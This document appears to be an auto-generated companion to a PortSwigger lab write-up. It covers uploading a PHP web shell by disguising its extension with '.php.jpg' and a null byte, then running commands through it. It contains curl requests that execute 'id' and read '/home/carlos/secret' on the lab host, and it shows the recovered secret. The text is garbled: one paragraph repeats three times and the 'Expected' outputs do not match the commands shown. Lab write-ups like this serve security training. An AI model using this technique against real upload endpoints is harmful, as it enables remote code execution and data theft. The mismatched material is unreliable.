# Web shell upload via obfuscated file extension

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76641424C11DEB12`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/File-Upload-Vulnerabilities/FUV-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via obfuscated file extension! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via obfuscated file extension! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Web shell upload via obfuscated file extension and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

curl, file

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities]
└─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id"                     
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities]
└─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php.jpg --get --data-urlencode "cmd=cat /home/carlos/secret"

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities]
└─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id"                     
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities]
└─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=cat /home/carlos/secret"
FFNCTnwaWTITzEr6MKrDhRN5FfTAS3XV

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities]
└─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id"                     
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/File-Upload-Vulnerabilities/FUV-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
